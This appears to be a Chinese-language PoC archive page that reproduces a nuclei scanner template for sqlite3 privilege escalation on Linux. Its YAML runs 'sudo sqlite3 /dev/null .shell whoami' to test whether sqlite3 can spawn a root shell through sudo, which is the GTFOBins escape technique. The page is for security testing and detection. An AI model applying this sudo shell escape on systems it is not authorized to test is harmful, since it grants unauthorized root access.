---
title: 'privesc-sqlite3: sqlite3 - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: sqlite3
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-sqlite3.yaml
biupoc_url: https://poc.biu.life/ti/GhgKhEMeWUZJ3hvHSDX3YqWnJ4EkCnEBKdD5Cd994xeGaKr4Zx5bMy56BoJBc1MkIh2MfyvKkLnHwlOGRJ0cUA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-sqlite3.yaml
- https://gtfobins.org/gtfobins/sqlite3/
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates
---

# privesc-sqlite3: sqlite3 - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GhgKhEMeWUZJ3hvHSDX3YqWnJ4EkCnEBKdD5Cd994xeGaKr4Zx5bMy56BoJBc1MkIh2MfyvKkLnHwlOGRJ0cUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sqlite3
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

sqlite3 is a lightweight, self-contained, and serverless SQL database engine. It is widely used in embedded systems, mobile devices, and small to medium-sized applications.

## PoC

```yaml
id: privesc-sqlite3

info:
  name: sqlite3 - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    sqlite3 is a lightweight, self-contained, and serverless SQL database engine. It is widely used in embedded systems, mobile devices, and small to medium-sized applications.
  reference:
    - https://gtfobins.github.io/gtfobins/sqlite3/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,sqlite3,privesc,local,sqli

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      sqlite3 /dev/null '.shell whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo sqlite3 /dev/null '.shell whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a0046304402200f0afeed1739cd99e8c9d01aa53dc8693eb6d09928501858d15168b504648d390220020ace7ca6bc9f86893909493966dbda02df6945518d9ba3c02e35d170d728a0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-sqlite3-sqlite3-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-sqlite3-sqlite3-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-sqlite3.yaml
- https://gtfobins.org/gtfobins/sqlite3/
- https://mygit.osfipin.com/release/139076779
- https://github.com/projectdiscovery/nuclei-templates
